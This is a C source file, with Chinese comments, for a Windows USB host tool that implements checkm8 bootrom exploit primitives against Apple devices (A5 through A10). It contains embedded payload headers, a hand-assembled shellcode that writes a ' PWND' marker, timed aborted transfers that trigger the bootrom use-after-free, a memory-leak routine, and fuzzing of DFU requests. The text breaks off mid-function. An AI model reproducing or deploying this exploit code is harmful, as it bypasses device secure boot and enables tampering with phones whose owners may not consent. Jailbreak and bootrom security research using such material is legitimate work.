/* xHCI 测试工具：init / info / ports / rd / wr / reset */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <winioctl.h>
#include <sapi.h>
#include "payload_embed.h"
#include "payload_embed_a5.h"   /* A5 三个 CPID 的 payload / overwrite */
#include "payload_embed_a7.h"
#include "payload_embed_a7c.h"   /* A7 checkra1n payload（928 字节）*/   /* A7 (S5L8960) 64 位 notA9 + handler */
#include "payload_embed_a9.h"    /* A9 (S5L8000/8003) payload + handler（gaster 原样） */
#include "payload_yolo_a10.h"
#include "payload_yolo_a10_1337.h"
#include "payload_yolo_a10_L.h"    /* A10 (T8010) checkra1n yolo shellcode（ra1npoc，MIT） */

/* ---- 离线 TTS：读出提示语，说完才返回（无语音时静默跳过） ---- */
static void SpeakText(const wchar_t *text)
{
    ISpVoice *v = NULL;
    HRESULT hr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    if (FAILED(hr) && hr != (HRESULT)RPC_E_CHANGED_MODE) return;
    if (SUCCEEDED(CoCreateInstance(&CLSID_SpVoice, NULL, CLSCTX_ALL,
                                   &IID_ISpVoice, (void **)&v)) && v) {
        v->lpVtbl->Speak(v, text, SPF_DEFAULT, NULL);
        v->lpVtbl->Release(v);
    }
    if (SUCCEEDED(hr)) CoUninitialize();
}

#define IMAG_XHCI_INIT   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x900, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_PORT   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x901, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CTRL   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x902, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_STOP   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x903, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_LEAK   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x904, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_INFO   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x905, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_RDREG  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x906, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_WRREG  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x907, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_DUMP   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x908, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_NOOP   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x909, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CMDTEST CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90A, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CFGEP  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90B, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_EVALCTX CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90C, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_SETBSR  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90D, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_SETFLAGS CTL_CODE(FILE_DEVICE_UNKNOWN, 0x918, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_STATS   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x91B, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_REBUILD CTL_CODE(FILE_DEVICE_UNKNOWN, 0x917, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_PROBE   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90E, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CAPS    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90F, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_STOPEP  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x910, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_SETADDR CTL_CODE(FILE_DEVICE_UNKNOWN, 0x911, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_ASYNC   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x912, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CMDLOOP CTL_CODE(FILE_DEVICE_UNKNOWN, 0x913, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_SUBMIT  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x914, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_ABORT   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x915, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_BULK    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x916, METHOD_BUFFERED, FILE_ANY_ACCESS)

typedef struct {
    unsigned char  rt, req;
    unsigned short val, idx, len;      /* len = 写进 SETUP 的 wLength */
    unsigned long  timeout;
    unsigned long  outcc;
    unsigned long  outnt;
    unsigned long  dataLen;            /* 数据阶段实际长度；0 = 同 len（A5 溢出用） */
    unsigned long  outresid;           /* 传输事件原始 residual */
} CTRL_REQ;

typedef struct {
    unsigned long MaxSlots, MaxPorts, SlotId, Port, Connected;
    unsigned long CmdRingLo, EvtRingLo, DcbaLo, CrcrAtInit, CrcrNow, UsbStsNow, MaxScratch;
} INFO;

static HANDLE h;

/* 通用控制传输：返回 NTSTATUS 结果码，*pcc 带回 xHCI 完成码，数据拷到 out */
static unsigned short g_ctrl_to = 1500;   /* 控制传输超时 ms，可按抓包调整 */
static unsigned long  g_ctrl_noretry = 0; /* 1 = 该次控制传输失败（cc=4/超时）绝不重发 */
static unsigned long g_lastResid = 0;     /* 最近一次传输事件的原始 residual */


/* ================= 全量埋点（对比 macOS 抓包用）=================
   每个控制传输记一行：阶段、请求、wLength/数据长度、完成码、耗时、包数。
   包数 = ceil(数据长度 / 64)：这是我们能控制、又会直接影响设备侧分配的变量。 */
static FILE *g_tlog = NULL;
static LARGE_INTEGER g_freq, g_t0;
static const char *g_phase = "init";
static long long g_traceStart = 0;

static long long now_us(void)
{
    LARGE_INTEGER c;
    QueryPerformanceCounter(&c);
    if (!g_freq.QuadPart) QueryPerformanceFrequency(&g_freq);
    if (!g_t0.QuadPart) g_t0 = c;
    return (long long)((c.QuadPart - g_t0.QuadPart) * 1000000LL / g_freq.QuadPart);
}

/* 忙等：checkm8 收尾的间隔是几百微秒，Sleep 的精度（15.6ms）差三个数量级 */
static void busy_us(unsigned long us)
{
    long long t0 = now_us();
    while (now_us() - t0 < (long long)us) { /* spin */ }
}

static void tlog_open(void)
{
    g_tlog = fopen("trace-win.csv", "w");
    g_traceStart = now_us();
    if (g_tlog) {
        fprintf(g_tlog, "t_us,phase,dir,rt,req,val,idx,wlen,dlen,cc,pkts,dur_us\n");
        fflush(g_tlog);
    }
}

static void tlog_mark(const char *phase)
{
    g_phase = phase;
    if (g_tlog) {
        fprintf(g_tlog, "%lld,MARK,--,,,,,,,0,0,0\n", now_us() - g_traceStart);
        fflush(g_tlog);
    }
}

static void tlog_row(int rt, int req, int val, int idx, int wlen, int dlen,
                     unsigned long cc, long long dur)
{
    int pk = (dlen > 0) ? ((dlen + 63) / 64) : 0;
    if (!g_tlog) return;
    fprintf(g_tlog, "%lld,%s,%s,0x%02X,0x%02X,0x%04X,0x%04X,%d,%d,%lu,%d,%lld\n",
            now_us() - g_traceStart, g_phase, (rt & 0x80) ? "IN" : "OUT",
            rt & 0xFF, req & 0xFF, val & 0xFFFF, idx & 0xFFFF, wlen, dlen, cc, pk, dur);
    fflush(g_tlog);
}

static int do_ctrl(int rt, int req, int val, int idx, int len,
                   unsigned char *outbuf, unsigned long *pcc)
{
    long long _t0 = now_us();
    static unsigned char buf[8192];
    CTRL_REQ q;
    DWORD got = 0;
    ZeroMemory(&q, sizeof(q));
    ZeroMemory(buf, sizeof(buf));
    q.rt = (unsigned char)rt; q.req = (unsigned char)req;
    q.val = (unsigned short)val; q.idx = (unsigned short)idx;
    q.len = (unsigned short)len;
    q.timeout = (unsigned long)(g_ctrl_to & 0xFFFF) | (g_ctrl_noretry ? 0x80000000UL : 0);
    int r = ioctl(IMAG_XHCI_CTRL, &q, sizeof(q), buf, sizeof(buf), &got);
    CTRL_REQ *rr = (CTRL_REQ *)buf;
    if (pcc) *pcc = rr->outcc;
    g_lastResid = rr->outresid;
    if (outbuf) memcpy(outbuf, buf + sizeof(CTRL_REQ), len > 0 && len < 4096 ? len : 0);
    tlog_row(rt, req, val, idx, len, len, (pcc ? *pcc : 0), now_us() - _t0);
    return r;
}


/* 读设备上下文里 EP0 的状态：0=Disabled 1=Running 2=Halted 3=Stopped */
static unsigned long ep0_state(void)
{
    static unsigned char b[640];
    DWORD g = 0;
    if (ioctl(IMAG_XHCI_DUMP, NULL, 0, b, sizeof(b), &g)) return 0xFF;
    unsigned long *ep = (unsigned long *)(b + 224 + 32);   /* DEV 块 + 插槽上下文 32B */
    return ep[0] & 7;
}


/* 命令环生产索引（用于判断是否卡在回绕点） */
static unsigned long cmd_idx(void)
{
    static unsigned char b[640];
    DWORD g = 0;
    if (ioctl(IMAG_XHCI_DUMP, NULL, 0, b, sizeof(b), &g)) return 0xFFFFFFFF;
    unsigned long *st8 = (unsigned long *)(b + 416);
    return st8[5];
}


/* 事件环消费索引 */
static unsigned long evt_idx(void)
{
    static unsigned char b[640];
    DWORD g = 0;
    if (ioctl(IMAG_XHCI_DUMP, NULL, 0, b, sizeof(b), &g)) return 0xFFFFFFFF;
    unsigned long *st8 = (unsigned long *)(b + 416);
    return st8[6];
}

/* ---------- checkm8 需要的原语 ---------- */

typedef struct {
    unsigned char  rt, req;
    unsigned short val, idx, len;
    unsigned short dataLen;      /* 0 = 与 len 相同；否则数据阶段单独长度 */
    unsigned long  setupDelayUs; /* SETUP 与数据之间的间隙 */
    unsigned long  delayUs;
    unsigned long  outcc, outsent, outnt, outrestart, outresid;
    unsigned long  outdata[4];
    unsigned long  splitLen;      /* >0：数据阶段在 splitLen 处暂停 splitDelayUs 再补发 */
    unsigned long  splitDelayUs;
    unsigned long  noStatus;      /* 1=不写 Status TRB（raw：发完数据直接停/续下一条 SETUP） */
} ASYNC_REQ;

/* 微秒级忙等（Sleep 的精度只有 15.6ms，checkm8 的时序要求微秒级） */
static void udelay(unsigned long us)
{
    LARGE_INTEGER f, a, b;
    QueryPerformanceFrequency(&f);
    QueryPerformanceCounter(&a);
    do { QueryPerformanceCounter(&b); }
    while ((unsigned long)((b.QuadPart - a.QuadPart) * 1000000ULL / f.QuadPart) < us);
}

/* 提交后取消：返回 xHCI 完成码，*sent = 实际传输字节数 */
static unsigned long g_lastRst = 0;
static unsigned short g_asyncDataLen = 0;
static unsigned long  g_asyncSetupDelay = 0;   /* SETUP 与数据之间的间隙 */   /* 非 0 时覆盖 async 的数据阶段长度 */
static unsigned long  g_asyncSplitLen = 0;     /* >0：数据阶段在 splitLen 处暂停 */
static unsigned long  g_asyncSplitDelayUs = 0; /* 分段之间的等待（µs） */
static unsigned long  g_asyncNoStatus = 0;     /* 1=不写 Status TRB */
static unsigned long  g_a5DelayUs = 250;
static unsigned long  g_a5LastData[4] = {0};  /* 最近一次 async 收到的前 16 字节 */     /* A5 每次传输后等多久再取消 */


/* fire-and-forget: submit SETUP(+DATA) only, no wait, no cancel */
static unsigned long submit_ctrl(int rt, int req, int val, int idx, int len,
                                 const unsigned char *data, int dataLen)
{
    static unsigned char inbuf[64 + 4096];
    ASYNC_REQ q;
    int dlen = dataLen ? dataLen : len;
    ZeroMemory(&q, sizeof(q));
    q.rt = (unsigned char)rt; q.req = (unsigned char)req;
    q.val = (unsigned short)val; q.idx = (unsigned short)idx;
    q.len = (unsigned short)len;
    q.dataLen = (unsigned short)dlen;
    q.delayUs = 0;
    memcpy(inbuf, &q, sizeof(q));
    if (dlen && data) memcpy(inbuf + sizeof(q), data, dlen);
    {
        DWORD g = 0;
        unsigned long out = 0;
        ioctl(IMAG_XHCI_SUBMIT, inbuf, sizeof(q) + (dlen ? dlen : 0), &out, sizeof(out), &g);
        return out;
    }
}

static unsigned long async_ctrl(int rt, int req, int val, int idx, int len,
                                const unsigned char *data, unsigned long delayUs,
                                unsigned long *sent)
{
    long long _t0 = now_us();
    static unsigned char inbuf[64 + 4096];
    static unsigned char outbuf[64];
    ASYNC_REQ q;
    ZeroMemory(&q, sizeof(q));
    q.rt = (unsigned char)rt; q.req = (unsigned char)req;
    q.val = (unsigned short)val; q.idx = (unsigned short)idx;
    q.len = (unsigned short)len;
    q.dataLen = g_asyncDataLen ? g_asyncDataLen : (unsigned short)len;
    q.setupDelayUs = g_asyncSetupDelay;
    q.delayUs = delayUs;
    q.splitLen = g_asyncSplitLen;
    q.splitDelayUs = g_asyncSplitDelayUs;
    q.noStatus = g_asyncNoStatus;
    memcpy(inbuf, &q, sizeof(q));
    {
        int dl = q.dataLen;
        if (dl && data) memcpy(inbuf + sizeof(q), data, dl);
        DWORD g = 0;
        ioctl(IMAG_XHCI_ASYNC, inbuf, sizeof(q) + (dl ? dl : 0), outbuf, sizeof(outbuf), &g);
    }
    ASYNC_REQ *rr = (ASYNC_REQ *)outbuf;
    if (sent) *sent = rr->outsent;
    g_lastResid = rr->outresid;
    memcpy(g_a5LastData, rr->outdata, sizeof(g_a5LastData));
    g_lastRst = rr->outrestart;
    tlog_row(rt, req, val, idx, len, (int)rr->outsent, rr->outcc, now_us() - _t0);
    return rr->outcc;
}

/* A5 专用传输原语：**不发状态阶段**。
   实测结论：A5 的 bootrom 在控制传输被中断之后，就不再完成后续传输的
   状态阶段；而 xHCI 的同步控制传输只有走到状态阶段才会产生完成事件，
   于是"任意一次 async 之后，所有 do_ctrl 都变成 cc=0xFFFF0000 无事件"。
   参考实现（checkm8-a5）本来也是全程 ctrlReq_SETUP + send_out，
   从来不主动发状态阶段，所以整条流程都必须走这条不带状态的路。 */
static unsigned long a5_xfer(int rt, int req, int val, int idx, int wlen,
                             const unsigned char *data, int dlen)
{
    static unsigned char tmp[4096];
    unsigned long cc = 0;

    g_ctrl_to = 300;
    if (dlen == 0) {
        do_ctrl(rt, req, val, idx, 0, NULL, &cc);
    } else if (rt & 0x80) {
        ZeroMemory(tmp, sizeof(tmp));
        do_ctrl(rt, req, val, idx, wlen, tmp, &cc);
        if (data && wlen > 0) memcpy((void *)data, tmp, wlen > 4096 ? 4096 : wlen);
    } else {
        do_ctrl_out_ex(rt, req, val, idx, wlen, data, dlen, 300, &cc);
    }
    g_ctrl_to = 1500;
    return cc;
}

/* 读序列号字符串（UTF-16LE → ASCII），用于判断是否已 PWND */
static int read_serial(char *out, int max)
{
    static unsigned char b[512];
    unsigned char dd[18];
    unsigned long cc;

    out[0] = 0;
    /* 先读设备描述符拿 iSerialNumber —— A4 是 3，A6 是 4，不能写死 */
    ZeroMemory(dd, sizeof(dd));
    do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &cc);
    unsigned idx = dd[16];
    if (idx == 0) return 0;

    ZeroMemory(b, sizeof(b));
    do_ctrl(0x80, 6, (0x03 << 8) | idx, 0x0409, 255, b, &cc);
    /* 传输失败、或者描述符长度不对，都换 0x040A 再试一次。
       A5（iPod touch 5）的 bootrom 只认 0x040A，给 0x0409 会返回无效数据，
       长度字段还偏偏大于 2，光看长度判断会漏掉。 */
    if ((cc != 1 && cc != 13) || b[0] <= 2 || (b[0] & 1)) {
        ZeroMemory(b, sizeof(b));
        do_ctrl(0x80, 6, (0x03 << 8) | idx, 0x040A, 255, b, &cc);
    }
    int n = b[0];
    if (n <= 2) return 0;
    int k = 0;
    for (int i = 2; i < n && k < max - 1; i += 2) {
        unsigned short ch = b[i] | (b[i + 1] << 8);
        out[k++] = (ch < 128) ? (char)ch : '?';
    }
    out[k] = 0;
    return k;
}

/* 探针 payload（0x40 字节，位置无关）：
       push {r4,lr}
       ldr  r0,=0x3402DE00      ; 串号字符串缓冲
   loop: ldrb r1,[r0]; cmp r1,#0; beq found; adds r0,#1; b loop
   found: ldr r1,=" PWND"; str r1,[r0]; movs r0,#0; pop {r4,pc}
   只写标记、不改任何表项，跑完安全返回 —— 用来判定 overwrite 到底有没有写中。 */
static const unsigned char g_a5_marker[0x40] = {
    0xB5,0x10, 0x46,0xC0, 0x48,0x04, 0x78,0x01,
    0x29,0x00, 0xD0,0x02, 0x30,0x01, 0xE7,0xFA,
    0x49,0x02, 0x60,0x01, 0x20,0x00, 0xBD,0x10,
    0x00,0xDE,0x02,0x34,   /* 0x3402DE00 */
    0x20,0x50,0x57,0x4E,   /* " PWND" */
    0x00,0x00,0x00,0x00, 0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00, 0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00, 0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00, 0x00,0x00,0x00,0x00
};

/* DFU GET_STATUS：bState 在第 5 字节。
   2 = dfuIDLE（正常待命）  6 = dfuMANIFEST-SYNC（在等复位）  7 = dfuMANIFEST  10 = dfuERROR
   设备对 6 字节的请求会回一个满 64 字节包（babble），所以直接按 0x40 请求。 */
static unsigned long a5_status(const char *tag)
{
    static unsigned char st[0x40];
    unsigned long cc = 0;
    ZeroMemory(st, sizeof(st));
    do_ctrl(0xA1, 3, 0, 0, 0x40, st, &cc);
    printf("  [status %s] cc=%lu state=%u\n", tag, cc, st[4]);
    return (cc == 1 || cc == 13) ? st[4] : 0xFF;
}

/* 复位之后必须等设备自己从 MANIFEST 退回 dfuIDLE：
   只有真正退出 DFU 那一下，bootrom 才会 free 掉 io_buffer，
   全局数据阶段指针才会变成悬空 —— UAF 就是这么来的。
   参考实现这一步是由 USB 库的重枚举状态机隐式拖了几百毫秒。 */
/* 读 idProduct：1227 = DFU，1281 = Recovery（iBoot）。
   用来确认阶段之间那次复位之后设备到底是回 DFU 还是跑飞进了恢复模式。 */
static int a5_pid(void)
{
    static unsigned char b[0x40];
    unsigned long cc = 0;
    ZeroMemory(b, sizeof(b));
    do_ctrl(0x80, 6, 0x0100, 0, 0x40, b, &cc);
    if (b[1] != 1) return -1;
    return b[10] | (b[11] << 8);
}

/* 验证「总线复位之后 offset 是否保留」：每次复位后发一个 256 字节 DNLOAD。
   如果 offset 真的累计，若干轮后会撞上 capacity 检查（err=8）。 */
static int cmd_dfutest2(unsigned long port)
{
    unsigned char buf[0x800];
    unsigned char st[8];
    unsigned long cc = 0, cc2 = 0;
    int i;

    int noreset = getenv("NO_RESET") != NULL;
    int total = getenv("N") ? atoi(getenv("N")) : 12;
    int chunk = getenv("BIG") ? 0x800 : 0x100;
    a5_reset((int)port);

    for (i = 0; i < total; i++) {
        if (!noreset) a5_reset((int)port);
        memset(buf, 0x55, sizeof(buf));
        do_ctrl_out(0x21, 1, 0, 0, chunk, buf, &cc);
        memset(st, 0, sizeof(st));
        do_ctrl(0xA1, 3, 0, 0, 6, st, &cc2);
        if (cc != 1 || st[0] != 0 || (i % 32) == 0)
            printf("[%d] DNLOAD(%d) cc=%lu | status=%u state=%u  (已写 %d KB)\n",
                   i, chunk, cc, st[0], st[4], (i + 1) * chunk / 1024);
        if (cc != 1 || st[0] != 0) { printf(">>> 异常停止于第 %d 次\n", i); break; }
    }
    do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
    printf("CLRSTATUS cc=%lu\n", cc);

    /* 关键：ERROR 之后清状态，再发一个小包，看 offset 是否被一起清零 */
    memset(buf, 0x11, sizeof(buf));
    do_ctrl_out(0x21, 1, 0, 0, 0x40, buf, &cc);
    memset(st, 0, sizeof(st));
    do_ctrl(0xA1, 3, 0, 0, 6, st, &cc2);
    printf("CLRSTATUS 后 DNLOAD(64) cc=%lu status=%u state=%u\n", cc, st[0], st[4]);
    return 0;
}


/* DFU 上传镜像（合法流程）：2048 字节一块、wValue=块号、末尾零长度块。
   用于上传正版 iBSS —— 签名由 bootrom 离线校验，不需要 TSS。 */
static int cmd_dfuimg(unsigned long port, const char *path)
{
    FILE *f = fopen(path, "rb");
    unsigned char st[8];
    unsigned char *img;
    long n, off = 0;
    int blk = 0, len;
    unsigned long cc = 0, c2 = 0;

    if (!f) { printf("打不开 %s\n", path); return 1; }
    fseek(f, 0, SEEK_END); n = ftell(f); fseek(f, 0, SEEK_SET);
    img = (unsigned char *)malloc(n);
    if (!img) { fclose(f); return 1; }
    if (fread(img, 1, n, f) != (size_t)n) { fclose(f); free(img); return 1; }
    fclose(f);
    printf("镜像 %s, %ld 字节\n", path, n);

    a5_reset((int)port);
    while (off < n) {
        len = (n - off > 2048) ? 2048 : (int)(n - off);
        do_ctrl_out(0x21, 1, blk, 0, len, img + off, &cc);
        memset(st, 0, sizeof(st));
        do_ctrl(0xA1, 3, 0, 0, 6, st, &c2);
        if (cc != 1) {
            printf("块 %d 失败 cc=%lu status=%u state=%u\n", blk, cc, st[0], st[4]);
            free(img); return 1;
        }
        if ((blk % 16) == 0) printf("  块 %d  (%ld/%ld)\n", blk, off, n);
        off += len; blk++;
    }
    do_ctrl_out(0x21, 1, blk, 0, 0, NULL, &cc);
    printf("末尾零长度块 wValue=%d cc=%lu\n", blk, cc);
    free(img);

    printf("等待设备跳转到 iBSS…\n");
    Sleep(3000);
    memset(st, 0, sizeof(st));
    do_ctrl(0x80, 6, 0x0100, 0, 18, st, &cc);
    printf("重新枚举 cc=%lu idV=%02X%02X idP=%02X%02X\n", cc, st[9], st[8], st[11], st[10]);
    return 0;
}


/* 一次性批量测试：把静态分析里所有"未覆盖但合法"的请求全打一遍。
   每步之后用 GETSTATE 判断设备是否还活着，死了立刻停并报告停在哪一步。 */
static int alive(unsigned long *ccout)
{
    unsigned char st[4] = {0};
    unsigned long cc = 0;
    do_ctrl(0xA1, 5, 0, 0, 1, st, &cc);
    if (ccout) *ccout = cc;
    return cc == 1;
}

static int cmd_dfubatch(unsigned long port)
{
    unsigned char buf[0x800];
    unsigned char st[8];
    unsigned long cc = 0;
    int i, bad = 0;

    {
        unsigned long d6[2] = { 0, 0 };
        int r = ioctl(IMAG_XHCI_REBUILD, NULL, 0, d6, sizeof(d6), NULL);
        printf("rebuild rc=%d slot=%lu st=%lu\n", r, d6[0], d6[1]);
    }
    a5_reset((int)port);

    /* A. UPLOAD（bRequest 2）——从未测过，若实现即内存读取通道 */
    for (i = 0; i < 3; i++) {
        static const int ln[3] = { 8, 64, 0x800 };
        memset(buf, 0, sizeof(buf));
        do_ctrl(0xA1, 2, 0, 0, ln[i], buf, &cc);
        printf("A UPLOAD len=%4d cc=%lu\n", ln[i], cc);
        if (cc == 1) {
            printf("   ★ 返回数据: %02X %02X %02X %02X %02X %02X %02X %02X\n",
                   buf[0], buf[1], buf[2], buf[3], buf[4], buf[5], buf[6], buf[7]);
        }
    }

    /* B. DETACH（bRequest 0） */
    do_ctrl_out(0x21, 0, 0, 0, 0, NULL, &cc);
    printf("B DETACH cc=%lu\n", cc);

    /* C/D/E. 端点收件人的 GET_STATUS / CLEAR_FEATURE / SET_FEATURE，wIndex 扫 0..7 */
    for (i = 0; i < 8; i++) {
        memset(st, 0, sizeof(st));
        do_ctrl(0x82, 0, 0, i, 2, st, &cc);
        printf("C GET_STATUS ep%d cc=%lu", i, cc);
        do_ctrl_out(0x02, 1, 0, i, 0, NULL, &cc);
        printf(" | CLEAR_FEATURE cc=%lu", cc);
        do_ctrl_out(0x02, 3, 0, i, 0, NULL, &cc);
        printf(" | SET_FEATURE cc=%lu\n", cc);
    }

    /* F. SET_FEATURE device（含 test mode 分支） */
    for (i = 0; i < 4; i++) {
        do_ctrl_out(0x00, 3, i, 0, 0, NULL, &cc);
        printf("F SET_FEATURE dev val=%d cc=%lu\n", i, cc);
    }

    /* G. SET_CONFIGURATION 0/1/2 */
    for (i = 0; i < 3; i++) {
        do_ctrl_out(0x00, 9, i, 0, 0, NULL, &cc);
        printf("G SET_CONFIG %d cc=%lu\n", i, cc);
    }

    /* H. GET/SET_INTERFACE */
    for (i = 0; i < 4; i++) {
        memset(st, 0, sizeof(st));
        do_ctrl(0x81, 10, 0, i, 1, st, &cc);
        printf("H GET_INTERFACE %d cc=%lu", i, cc);
        do_ctrl_out(0x01, 11, 0, i, 0, NULL, &cc);
        printf(" | SET_INTERFACE cc=%lu\n", cc);
    }

    if (!alive(&cc)) { printf(">>> 设备在标准请求阶段失去响应\n"); return 0; }

    /* I. manifest 状态机：DNLOAD(0x800) → DNLOAD(0) → GETSTATUS ×4 */
    memset(buf, 0x5A, sizeof(buf));
    do_ctrl_out(0x21, 1, 0, 0, 0x800, buf, &cc);
    printf("I DNLOAD(2048) cc=%lu\n", cc);
    do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
    printf("I DNLOAD(0)    cc=%lu\n", cc);
    for (i = 0; i < 4; i++) {
        memset(st, 0, sizeof(st));
        do_ctrl(0xA1, 3, 0, 0, 6, st, &cc);
        printf("I GETSTATUS[%d] cc=%lu bytes=%02X %02X %02X %02X %02X %02X state=%u\n",
               i, cc, st[0], st[1], st[2], st[3], st[4], st[5], st[4]);
        if (cc != 1) { bad++; break; }
    }

    /* J. 配置切换 × 传输：如果 SET_CONFIGURATION 会释放/重建缓冲，
         而 DFU 仍持有旧指针，这里会暴露（UAF 候选，全部合法包） */
    memset(buf, 0x33, sizeof(buf));
    do_ctrl_out(0x21, 1, 0, 0, 0x800, buf, &cc);
    printf("J DNLOAD(2048) cc=%lu\n", cc);
    for (i = 0; i < 3; i++) {
        do_ctrl_out(0x00, 9, 0, 0, 0, NULL, &cc);
        printf("J SET_CONFIG(0) cc=%lu", cc);
        do_ctrl_out(0x00, 9, 1, 0, 0, NULL, &cc);
        printf(" | SET_CONFIG(1) cc=%lu", cc);
        memset(buf, 0x44, sizeof(buf));
        do_ctrl_out(0x21, 1, 0, 0, 0x800, buf, &cc);
        printf(" | DNLOAD cc=%lu\n", cc);
        if (!alive(&cc)) { printf(">>> 配置切换后设备失去响应（第 %d 轮）\n", i); return 1; }
    }

    /* K. 用「总线复位」打断未完成的数据阶段——xHCI 能做的唯一一种打断。
       设备侧若在复位时释放缓冲却留下描述符，后续传输就会踩到已释放内存。 */
    for (i = 0; i < 3 && !getenv("SKIP_K"); i++) {
        /* 异步提交 0x800 的 DNLOAD，但只发 64 字节；200µs 后 Stop EP，
           再立刻端口复位——设备侧此时正处在"数据没传完"的中间态 */
        memset(buf, 0x66, sizeof(buf));
        g_asyncDataLen = 0x40;
        async_ctrl(0x21, 1, 0, 0, 0x800, buf, 200, &cc);
        g_asyncDataLen = 0;
        printf("K[%d] 半截传输后立刻总线复位\n", i);
        a5_reset((int)port);
        if (!alive(&cc)) { printf(">>> 复位打断后设备失去响应（第 %d 轮）\n", i); goto K_done; }
        memset(buf, 0x77, sizeof(buf));
        do_ctrl_out(0x21, 1, 0, 0, 0x800, buf, &cc);
        printf("K[%d] 复位后 DNLOAD cc=%lu\n", i, cc);
        if (!alive(&cc)) { printf(">>> 复位后 DNLOAD 导致设备失去响应\n"); goto K_done; }
    }

    K_done: ;

    /* L. 非法配置号：ROM 的 case 9 没有任何范围检查，
       看看把配置设成 0xFF/0x100/0xFFFF 之后，接口回调会做什么 */
    for (i = 0; i < 4; i++) {
        unsigned short v = (unsigned short)(i == 0 ? 0xFF : (i == 1 ? 0x100 : (i == 2 ? 0xFFFF : 0x7F)));
        do_ctrl_out(0x00, 9, v, 0, 0, NULL, &cc);
        printf("L[%d] SET_CONFIG(0x%04X) cc=%lu ", i, v, cc);
        memset(st, 0, sizeof(st));
        do_ctrl(0xA1, 3, 0, 0, 6, st, &cc);
        printf("| GETSTATUS cc=%lu state=%u ", cc, st[4]);
        memset(buf, 0x99, sizeof(buf));
        do_ctrl_out(0x21, 1, 0, 0, 0x800, buf, &cc);
        printf("| DNLOAD cc=%lu\n", cc);
        if (!alive(&cc)) { printf(">>> 非法配置号导致设备失去响应（0x%04X）\n", v); return 1; }
    }

    if (!alive(&cc)) printf(">>> manifest 之后设备失去响应\n");
    else printf("批量测试结束，设备仍存活\n");
    return bad;
}


/* TEST_MODE 深挖：SET_FEATURE(wValue=2) 的高字节是 test selector。
   ROM 里只做了 &0xf，没有校验 <=5 —— 试 0..15，看有没有越界/异常。 */
static int cmd_dfutm(unsigned long port)
{
    unsigned long cc = 0;
    int sel;

    int sel0 = getenv("SEL") ? atoi(getenv("SEL")) : 0;
    int sel1 = getenv("SEL") ? sel0 + 1 : 16;

    a5_reset((int)port);
    for (sel = sel0; sel < sel1; sel++) {
        do_ctrl_out(0x00, 3, 2, (sel << 8), 0, NULL, &cc);
        printf("sel=%2d SET_FEATURE(TEST_MODE) cc=%lu", sel, cc);
        if (!alive(&cc)) {
            int stg = a5_reset((int)port);
            printf("  → 设备无响应，复位 stage=%d", stg);
            if (!alive(&cc)) { printf("（复位也无法恢复）\n>>> 卡在 sel=%d\n", sel); return 1; }
            printf("（复位后恢复）\n");
        } else {
            printf("  仍存活\n");
        }
    }
    return 0;
}



/* checkm8 的 leak 原语：GET_DESCRIPTOR(string 4) 长度 0xC0，
   用极短超时中止 IN 传输，再重新请求看是否读到残留内存。 */
static int cmd_dfuleak(unsigned long port)
{
    static const unsigned long delays[6] = { 5, 20, 60, 150, 400, 1000 };
    unsigned char buf[0x120];
    unsigned long cc = 0, sent = 0;
    int i, k;

    a5_reset((int)port);
